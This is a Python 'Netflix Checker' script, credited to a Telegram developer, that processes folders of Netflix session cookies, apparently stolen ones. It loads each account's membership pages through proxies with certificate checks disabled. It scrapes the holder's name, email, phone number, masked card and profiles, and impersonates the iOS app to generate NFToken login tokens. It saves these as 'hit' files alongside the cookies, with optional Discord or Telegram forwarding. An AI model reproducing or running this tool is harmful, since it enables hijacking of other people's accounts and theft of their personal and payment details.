import copy
import html
import json
import os
import queue
import random
import re
import shutil
import string
import sys
import threading
import unicodedata
from datetime import datetime, timedelta, timezone

import requests
from urllib3.exceptions import InsecureRequestWarning

try:
    import yaml
except ImportError:
    yaml = None

DEFAULT_CONFIG = {
    "txt_fields": {
        "name": True,
        "email": True,
        "max_streams": True,
        "plan_price": True,
        "plan": True,
        "country": True,
        "member_since": True,
        "next_billing": True,
        "extra_members": True,
        "payment_method": True,
        "card": True,
        "phone": True,
        "quality": True,
        "hold_status": True,
        "email_verified": True,
        "membership_status": True,
        "profiles": True,
        "user_guid": False,
    },
    "nftoken": True,
    "add_emojis": "webhook",
    "notifications": {
        "webhook": {
            "enabled": False,
            "url": "",
            "mode": "full",
            "plans": ["premium", "standard_with_ads", "standard", "basic", "mobile"],
        },
        "telegram": {
            "enabled": False,
            "bot_token": "",
            "chat_id": "",
            "mode": "full",
            "plans": "all",
        },
    },
    "display": {
        "mode": "simple",
    },
    "retries": {
        "error_proxy_attempts": 4,
        "nftoken_attempts": 5,
    },
    "performance": {
        "request_timeout_seconds": 15,
        "fallback_account_page": False,
        "retry_incomplete_info": False,
        "nftoken_for_free": False,
    },
}

DEFAULT_YAML_CONFIG = """# Checker By: @DEVELOPER_RAIM
# Telegram: https://t.me/DEVELOPER_RAIM

# Netflix Checker configuration
# true/false fields let users turn output lines ON/OFF in generated txt.
txt_fields:
  name: true # account holder name
  email: true # account email
  plan: true # plan name
  country: true # country code
  member_since: true # account membership date
  quality: true # playback quality
  max_streams: true # max concurrent screens
  plan_price: true # plan price
  next_billing: true # next billing date
  payment_method: true # payment method type
  card: true # masked card / bank suffix
  phone: true # phone number
  hold_status: true # account hold status
  extra_members: true # whether extra members are enabled
  email_verified: true # email verification status
  membership_status: true # membership state
  profiles: true # profile names
  user_guid: false # user GUID extracted from account data

nftoken: true # allowed: "pc", "mobile", "both" or false (case-insensitive, true => "both")
add_emojis: "webhook" # allowed: false, "txt", "webhook", "both"; "webhook" = Discord/Telegram notification messages only (not TXT files); true => "both"

notifications:
  webhook:
    enabled: false # true to send output to Discord webhook
    url: "" # put full webhook URL here
    mode: "full" # allowed: "full", "cookie", "nftoken"
    plans: ["premium", "standard_with_ads", "standard", "basic", "mobile"] # use "all" or multiple like ["premium", "standard_with_ads", "standard", "basic", "mobile", "free"]

  telegram:
    enabled: false # true to send output to Telegram
    bot_token: "" # token from @BotFather
    chat_id: "" # your chat/channel id (example: "-1001234567890")
    mode: "full" # allowed: "full", "cookie", "nftoken"
    plans: "all" # use "all" or multiple like ["premium", "standard_with_ads", "standard", "basic", "mobile", "free"]

display:
  mode: "simple" # allowed: "log" or "simple"

retries:
  error_proxy_attempts: 4 # retry attempts on network/proxy errors (rotates proxy each try)
  nftoken_attempts: 5 # retry attempts for NFToken creation

performance:
  request_timeout_seconds: 15 # lower timeout = faster failure on bad proxies
  fallback_account_page: false # true = fetch /YourAccount as secondary fallback (slower)
  retry_incomplete_info: false # true = retry on partial account pages (slower, may recover some data)
  nftoken_for_free: false # true = also generate NFToken for free accounts (slower)
"""

BANNER = r"""
███╗░░██╗███████╗████████╗███████╗██╗░░░░░██╗██╗░░██╗  ░█████╗░░█████╗░░█████╗░██╗░░██╗██╗███████╗
████╗░██║██╔════╝╚══██╔══╝██╔════╝██║░░░░░██║╚██╗██╔╝  ██╔══██╗██╔══██╗██╔══██╗██║░██╔╝██║██╔════╝
██╔██╗██║█████╗░░░░░██║░░░█████╗░░██║░░░░░██║░╚███╔╝░  ██║░░╚═╝██║░░██║██║░░██║█████═╝░██║█████╗░░
██║╚████║██╔══╝░░░░░██║░░░██╔══╝░░██║░░░░░██║░██╔██╗░  ██║░░██╗██║░░██║██║░░██║██╔═██╗░██║██╔══╝░░
██║░╚███║███████╗░░░██║░░░██║░░░░░███████╗██║██╔╝╚██╗  ╚█████╔╝╚█████╔╝╚█████╔╝██║░╚██╗██║███████╗
╚═╝░░╚══╝╚══════╝░░░╚═╝░░░╚═╝░░░░░╚══════╝╚═╝╚═╝░░╚═╝  ░╚════╝░░╚════╝░░╚════╝░╚═╝░░╚═╝╚═╝╚══════╝

by @DEVELOPER_RAIM | Telegram: https://t.me/DEVELOPER_RAIM
"""

APP_VERSION = "4.6.0"

cookies_folder = "cookies"
output_folder = "output"
failed_folder = "failed"
broken_folder = "broken"
proxy_file = "proxy.txt"
DISCORD_WEBHOOK_USERNAME = "Netflix Checker by @DEVELOPER_RAIM"
DISCORD_WEBHOOK_AVATAR_URL = "https://i.ibb.co/XZLnRkFs/netflix-logo-png-2616.png"

lock = threading.Lock()
guid_lock = threading.Lock()
processed_emails = set()

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

BLOCKED_PROFILE_NAMES = {
    "kids", "profile", "profiles", "account", "membership", "netflix",
    "default", "browse", "settings", "sign out", "manage profiles", "home",
    "unknown", "null", "none", "true", "false", "primary", "member",
    "extra member", "kids profile", "my list", "help", "support",
}

COUNTRY_PLAN_CATALOG = {
    "IN": {
        "mobile": {"price": "₹149", "devices": 1, "downloads": 1, "quality": "480p (SD)"},
        "basic": {"price": "₹199", "devices": 1, "downloads": 1, "quality": "720p (HD)"},
        "standard": {"price": "₹499", "devices": 2, "downloads": 2, "quality": "1080p (Full HD)"},
        "premium": {"price": "₹649", "devices": 4, "downloads": 6, "quality": "4K (Ultra HD) + HDR & Spatial Audio"},
    },
    "US": {
        "standard_with_ads": {"price": "$8.99", "devices": 2, "downloads": 2, "quality": "1080p (Full HD)"},
        "standard": {"price": "$19.99", "devices": 2, "downloads": 2, "quality": "1080p (Full HD)"},
        "premium": {"price": "$26.99", "devices": 4, "downloads": 6, "quality": "4K (Ultra HD) + HDR & Spatial Audio"},
    },
}

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {name.lower(): name for name in ALL_NETFLIX_COOKIE_NAMES}


def decode_netflix_value(value):
    if value is None:
        return None
    cleaned = html.unescape(str(value))
    for src, dst in (("\\x20", " "), ("\\u00A0", " "), ("\\u00a0", " "), ("\\/", "/"), ('\\"', '"')):
        cleaned = cleaned.replace(src, dst)
    cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), cleaned)
    cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), cleaned)
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned or None


def canonicalize_netflix_cookie_name(name):
    normalized = str(name or "").strip()
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(normalized.lower(), normalized)


def has_required_netflix_cookies(cookie_dict):
    return isinstance(cookie_dict, dict) and all(decode_netflix_value(cookie_dict.get(k)) for k in LOGIN_REQUIRED_NETFLIX_COOKIES)


def split_netscape_cookie_columns(line):
    stripped = line.strip()
    if not stripped or (stripped.startswith("#") and not stripped.startswith("#HttpOnly_")):
        return []
    if stripped.startswith("#HttpOnly_"):
        stripped = stripped[len("#HttpOnly_"):]
    parts = stripped.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", stripped, maxsplit=6)
    return parts if len(parts) >= 7 else []


def cookies_dict_from_netscape(netscape_text):
    cookies = {}
    for line in netscape_text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            name = canonicalize_netflix_cookie_name(parts[5])
            if name in ALL_NETFLIX_COOKIE_NAMES or "netflix." in parts[0].lower():
                cookies[name] = parts[6]
    return cookies


def extract_netflix_cookie_bundles(content):
    entries = []
    for i, line in enumerate(content.splitlines()):
        parts = split_netscape_cookie_columns(line)
        if len(parts) < 7:
            continue
        name = canonicalize_netflix_cookie_name(parts[5])
        if name in ALL_NETFLIX_COOKIE_NAMES or "netflix." in parts[0].lower():
            entries.append((i, name, f"{parts[0]}\t{parts[1]}\t{parts[2]}\t{parts[3]}\t{parts[4]}\t{name}\t{parts[6]}"))
    if not entries:
        return []
    by_name = {}
    for pos, name, line in entries:
        by_name.setdefault(name, []).append((pos, line))
    total = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for idx in range(total):
        picked = []
        for items in by_name.values():
            if idx < len(items):
                picked.append(items[idx])
            elif len(items) == 1:
                picked.append(items[0])
        picked.sort(key=lambda x: x[0])
        netscape_text = "\n".join(x[1] for x in picked)
        bundles.append({
            "index": idx + 1,
            "total": total,
            "netscape_text": netscape_text,
            "cookies": cookies_dict_from_netscape(netscape_text),
        })
    return bundles


def _is_real_profile_name(name):
    cleaned = decode_netflix_value(name)
    if not cleaned:
        return False
    low = cleaned.strip().lower()
    if low in BLOCKED_PROFILE_NAMES or len(low) < 1 or len(low) > 32:
        return False
    if low.startswith(("http", "nfap", "guid_", "profile_")):
        return False
    if re.fullmatch(r"[0-9a-fA-F\-]{12,}", low):
        return False
    return True


def extract_profile_names(response_text):
    names = []
    seen = set()

    def _add(raw):
        cleaned = decode_netflix_value(raw)
        if not cleaned or not _is_real_profile_name(cleaned):
            return
        key = cleaned.lower()
        if key not in seen:
            seen.add(key)
            names.append(cleaned)

    for pattern in (
        r'"profiles"\s*:\s*\[[^\]]{0,3000}?\]',
        r'"profileName"\s*:\s*"([^"]+)"',
        r'"profileName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
    ):
        if pattern.endswith(r"\]"):
            for block in re.findall(pattern, response_text, flags=re.DOTALL):
                for found in re.findall(r'"(?:profileName|name)"\s*:\s*"([^"]+)"', block):
                    _add(found)
        else:
            for found in re.findall(pattern, response_text):
                _add(found)

    return ", ".join(names[:8]) if names else None


def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    simplified = unicodedata.normalize("NFKD", str(plan_name))
    simplified = "".join(ch for ch in simplified if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", simplified.lower()).strip("_") or "unknown"


def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value((info or {}).get("localizedPlanName"))
    price = (decode_netflix_value((info or {}).get("planPrice")) or "").replace(",", "")
    country = (decode_netflix_value((info or {}).get("countryOfSignup")) or "").upper()
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    norm = normalize_plan_key(raw_plan)
    if "ad" in norm and ("standard" in norm or "with_ads" in norm):
        return "standard_with_ads", "Standard with Ads"
    if "mobile" in norm or "ponsel" in norm:
        return "mobile", "Mobile"
    if "basic" in norm or "basico" in norm:
        return "basic", "Basic"
    if "premium" in norm or "4k" in norm or "uhd" in norm:
        return "premium", "Premium"
    if "standard" in norm:
        return "standard", "Standard"
    if country == "IN":
        if "149" in price:
            return "mobile", "Mobile"
        if "199" in price:
            return "basic", "Basic"
        if "499" in price:
            return "standard", "Standard"
        if "649" in price:
            return "premium", "Premium"
    return (norm or "unknown"), (raw_plan or "Unknown")


def enrich_plan_metadata(info, is_subscribed=True):
    data = dict(info or {})
    country = (decode_netflix_value(data.get("countryOfSignup")) or "").upper()
    plan_key, plan_label = derive_plan_info(data, is_subscribed)
    override = (COUNTRY_PLAN_CATALOG.get(country) or {}).get(plan_key) or {}
    if not decode_netflix_value(data.get("localizedPlanName")) and plan_label != "Unknown":
        data["localizedPlanName"] = plan_label
    if not decode_netflix_value(data.get("planPrice")) and override.get("price"):
        data["planPrice"] = override["price"]
    if not decode_netflix_value(data.get("maxStreams")) and override.get("devices"):
        data["maxStreams"] = str(override["devices"])
    if not decode_netflix_value(data.get("videoQuality")) and override.get("quality"):
        data["videoQuality"] = override["quality"]
    if override.get("downloads") is not None:
        data["downloadDevices"] = str(override["downloads"])
    return data


def extract_info_from_graphql_payload(response_text):
    try:
        payload = json.loads(response_text)
    except Exception:
        return {}
    data = payload.get("data") if isinstance(payload, dict) else None
    if not isinstance(data, dict):
        return {}

    growth = data.get("growthAccount") or {}
    current_profile = data.get("currentProfile") or {}
    current_plan = ((growth.get("currentPlan") or {}).get("plan") or {})
    next_billing = growth.get("nextBillingDate") or {}
    profiles = growth.get("profiles") or []

    real_profiles = []
    for p in profiles:
        if isinstance(p, dict):
            name = decode_netflix_value(p.get("name"))
            if _is_real_profile_name(name) and name not in real_profiles:
                real_profiles.append(name)

    growth_email = ((current_profile.get("growthEmail") or {}).get("email") or {}).get("value")
    info = {
        "accountOwnerName": decode_netflix_value(current_profile.get("name")),
        "email": decode_netflix_value(growth_email),
        "countryOfSignup": decode_netflix_value(((growth.get("countryOfSignUp") or {}).get("code"))),
        "memberSince": decode_netflix_value(growth.get("memberSince")),
        "nextBillingDate": decode_netflix_value(next_billing.get("localDate") or next_billing.get("date")),
        "userGuid": decode_netflix_value(growth.get("ownerGuid") or current_profile.get("guid")),
        "membershipStatus": decode_netflix_value(growth.get("membershipStatus")),
        "localizedPlanName": decode_netflix_value(current_plan.get("name")),
        "videoQuality": decode_netflix_value(current_plan.get("videoQuality")),
        "profiles": ", ".join(real_profiles) if real_profiles else None,
        "profilesDisplay": ", ".join(real_profiles) if real_profiles else None,
        "profileCount": len(real_profiles) if real_profiles else None,
    }
    return {k: v for k, v in info.items() if v not in (None, "", [], {})}


def extract_info(response_text):
    graphql_info = extract_info_from_graphql_payload(response_text)

    def _first(patterns):
        for pat in patterns:
            m = re.search(pat, response_text)
            if m:
                val = decode_netflix_value(m.group(1))
                if val:
                    return val
        return None

    info = {
        "accountOwnerName": graphql_info.get("accountOwnerName") or _first([r'"accountOwnerName"\s*:\s*"([^"]+)"', r'"ownerName"\s*:\s*"([^"]+)"']),
        "email": graphql_info.get("email") or _first([r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"']),
        "countryOfSignup": graphql_info.get("countryOfSignup") or _first([r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup"\s*:\s*"([^"]+)"']),
        "memberSince": graphql_info.get("memberSince") or _first([r'"memberSince"\s*:\s*"([^"]+)"']),
        "nextBillingDate": graphql_info.get("nextBillingDate") or _first([r'"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"T]+)T', r'"nextBillingDate"\s*:\s*"([^"]+)"']),
        "userGuid": graphql_info.get("userGuid") or _first([r'"userGuid"\s*:\s*"([^"]+)"']),
        "membershipStatus": graphql_info.get("membershipStatus") or _first([r'"membershipStatus"\s*:\s*"([^"]+)"']),
        "maxStreams": _first([r'"maxStreams"\s*:\s*"?([^",}]+)"?', r'"maxDeviceCount"\s*:\s*"?([^",}]+)"?']),
        "localizedPlanName": graphql_info.get("localizedPlanName") or _first([r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"']),
        "planPrice": _first([r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"formattedPrice"\s*:\s*"([^"]+)"']),
        "paymentMethodType": _first([r'"paymentMethodType"\s*:\s*"([^"]+)"']),
        "maskedCard": _first([r'"maskedCard"\s*:\s*"([^"]+)"', r'"paymentMethodLast4"\s*:\s*"([^"]+)"']),
        "phoneNumber": _first([r'"phoneNumber"\s*:\s*"([^"]+)"']),
        "videoQuality": graphql_info.get("videoQuality") or _first([r'"videoQuality"\s*:\s*"([^"]+)"', r'"maxVideoQuality"\s*:\s*"([^"]+)"']),
        "holdStatus": _first([r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)']),
        "emailVerified": _first([r'"emailVerified"\s*:\s*(true|false)']),
        "profilesDisplay": graphql_info.get("profilesDisplay") or extract_profile_names(response_text),
    }
    if info.get("profilesDisplay"):
        info["profileCount"] = len([x.strip() for x in info["profilesDisplay"].split(",") if x.strip()])
    return enrich_plan_metadata(info, is_subscribed=True)


def fetch_membership_api_info(session, proxy=None, timeout=15):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept": "application/json,text/plain,*/*",
    }
    for url in (
        "https://www.netflix.com/api/shakti/mre/membership",
        "https://www.netflix.com/api/shakti/mre/account",
    ):
        try:
            resp = session.get(url, headers=headers, proxies=proxy, timeout=timeout, verify=False)
            if resp.status_code == 200 and resp.text:
                parsed = extract_info(resp.text)
                if parsed.get("countryOfSignup") or parsed.get("membershipStatus") or parsed.get("localizedPlanName"):
                    return parsed
        except Exception:
            continue
    return {}


def get_account_page(session, proxy=None, request_timeout=15, fallback_account_page=False):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Encoding": "identity",
    }
    resp = session.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=request_timeout)
    if resp.status_code == 200 and resp.text:
        info = extract_info(resp.text)
        api_info = fetch_membership_api_info(session, proxy=proxy, timeout=request_timeout)
        merged = {**api_info, **{k: v for k, v in info.items() if v not in (None, "", "UNKNOWN")}}
        if fallback_account_page and not merged.get("profilesDisplay"):
            try:
                fb = session.get("https://www.netflix.com/YourAccount", headers=headers, proxies=proxy, timeout=request_timeout)
                if fb.status_code == 200 and fb.text:
                    fb_info = extract_info(fb.text)
                    merged = {**fb_info, **{k: v for k, v in merged.items() if v not in (None, "", "UNKNOWN")}}
            except Exception:
                pass
        return resp.text, resp.status_code, enrich_plan_metadata(merged, is_subscribed=True)
    return resp.text, resp.status_code, None


def create_nftoken(cookie_dict, attempts=5):
    nid = decode_netflix_value((cookie_dict or {}).get("NetflixId"))
    if not nid:
        return None, "Missing NetflixId"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={nid}"
    for _ in range(max(1, int(attempts))):
        try:
            r = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False)
            if r.status_code == 200:
                tok = ((((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
                token = decode_netflix_value(tok.get("token"))
                if token:
                    exp = tok.get("expires")
                    if isinstance(exp, (int, float)):
                        ts = int(exp) // 1000 if len(str(abs(int(exp)))) == 13 else int(exp)
                        exp_str = datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
                    else:
                        exp_str = (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")
                    return {"token": token, "expires_at_utc": exp_str}, None
        except Exception:
            continue
    return None, "NFToken API error"


def merge_config(default_cfg, user_cfg):
    merged = copy.deepcopy(default_cfg)
    if not isinstance(user_cfg, dict):
        return merged
    for k, v in user_cfg.items():
        if k in merged and isinstance(merged[k], dict) and isinstance(v, dict):
            merged[k] = merge_config(merged[k], v)
        else:
            merged[k] = v
    return merged


def load_config():
    path = "config.yml"
    if os.path.exists(path):
        if yaml is None:
            return copy.deepcopy(DEFAULT_CONFIG), "default"
        try:
            with open(path, "r", encoding="utf-8") as f:
                return merge_config(DEFAULT_CONFIG, yaml.safe_load(f) or {}), path
        except Exception:
            pass
    with open(path, "w", encoding="utf-8") as f:
        f.write(DEFAULT_YAML_CONFIG)
    return copy.deepcopy(DEFAULT_CONFIG), path


def build_account_detail_lines(config, info, is_subscribed):
    txt_fields = config.get("txt_fields", {})
    _, plan_label = derive_plan_info(info, is_subscribed)
    mapping = [
        ("name", "Name", info.get("accountOwnerName") or "UNKNOWN"),
        ("email", "Email", info.get("email") or "UNKNOWN"),
        ("country", "Country", info.get("countryOfSignup") or "UNKNOWN"),
        ("plan", "Plan", plan_label),
        ("member_since", "Member Since", info.get("memberSince") or "UNKNOWN"),
        ("quality", "Quality", info.get("videoQuality") or "UNKNOWN"),
        ("max_streams", "Streams", info.get("maxStreams") or "UNKNOWN"),
        ("plan_price", "Price", info.get("planPrice") or "N/A"),
        ("next_billing", "Next Billing", info.get("nextBillingDate") or "UNKNOWN"),
        ("payment_method", "Payment", info.get("paymentMethodType") or "N/A"),
        ("card", "Card", info.get("maskedCard") or "N/A"),
        ("phone", "Phone", info.get("phoneNumber") or "UNKNOWN"),
        ("hold_status", "Hold Status", info.get("holdStatus") or "No"),
        ("extra_members", "Extra Member", info.get("showExtraMemberSection") or "No"),
        ("email_verified", "Email Verified", info.get("emailVerified") or "Yes"),
        ("membership_status", "Membership Status", info.get("membershipStatus") or "UNKNOWN"),
        ("profiles", "Profiles", info.get("profilesDisplay") or "UNKNOWN"),
        ("user_guid", "User GUID", info.get("userGuid") or "UNKNOWN"),
    ]
    lines = []
    for key, label, val in mapping:
        if txt_fields.get(key, True):
            if key == "profiles" and info.get("profileCount"):
                lines.append(f"Profiles ({info['profileCount']}): {val}")
            else:
                lines.append(f"{label}: {val}")
    return lines


def main():
    os.makedirs(cookies_folder, exist_ok=True)
    os.makedirs(output_folder, exist_ok=True)
    os.makedirs(failed_folder, exist_ok=True)
    os.makedirs(broken_folder, exist_ok=True)
    config, src = load_config()
    print(BANNER)
    print(f"Loaded {src} | threads default: 30 | nftoken: {config.get('nftoken')}")
    files = [f for f in os.listdir(cookies_folder) if f.lower().endswith((".txt", ".json"))]
    if not files:
        print("No cookie files found in cookies/ folder.")
        return
    retries_cfg = config.get("retries", {})
    perf_cfg = config.get("performance", {})
    for fn in files:
        fp = os.path.join(cookies_folder, fn)
        with open(fp, "r", encoding="utf-8", errors="ignore") as f:
            bundles = extract_netflix_cookie_bundles(f.read())
        for b in bundles:
            cookies = b["cookies"]
            if not has_required_netflix_cookies(cookies):
                continue
            session = requests.Session()
            session.cookies.update(cookies)
            _, code, info = get_account_page(
                session,
                request_timeout=int(perf_cfg.get("request_timeout_seconds", 15)),
                fallback_account_page=bool(perf_cfg.get("fallback_account_page", False)),
            )
            if code == 200 and info:
                is_sub = str(info.get("membershipStatus") or "").lower() == "current_member"
                nft_data, _ = create_nftoken(cookies, attempts=int(retries_cfg.get("nftoken_attempts", 5))) if (config.get("nftoken") and is_sub) else (None, None)
                detail_lines = build_account_detail_lines(config, info, is_sub)
                out_name = f"hit_{fn}"
                out_body = "\n".join(detail_lines + ([f"NFToken: {nft_data['token']}"] if nft_data else []) + ["", b["netscape_text"]])
                with open(os.path.join(output_folder, out_name), "w", encoding="utf-8") as out_f:
                    out_f.write(out_body)
                print(f"[OK] {fn} -> {info.get('countryOfSignup')} | {info.get('localizedPlanName')} | Profiles: {info.get('profilesDisplay')}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nStopped by user.")
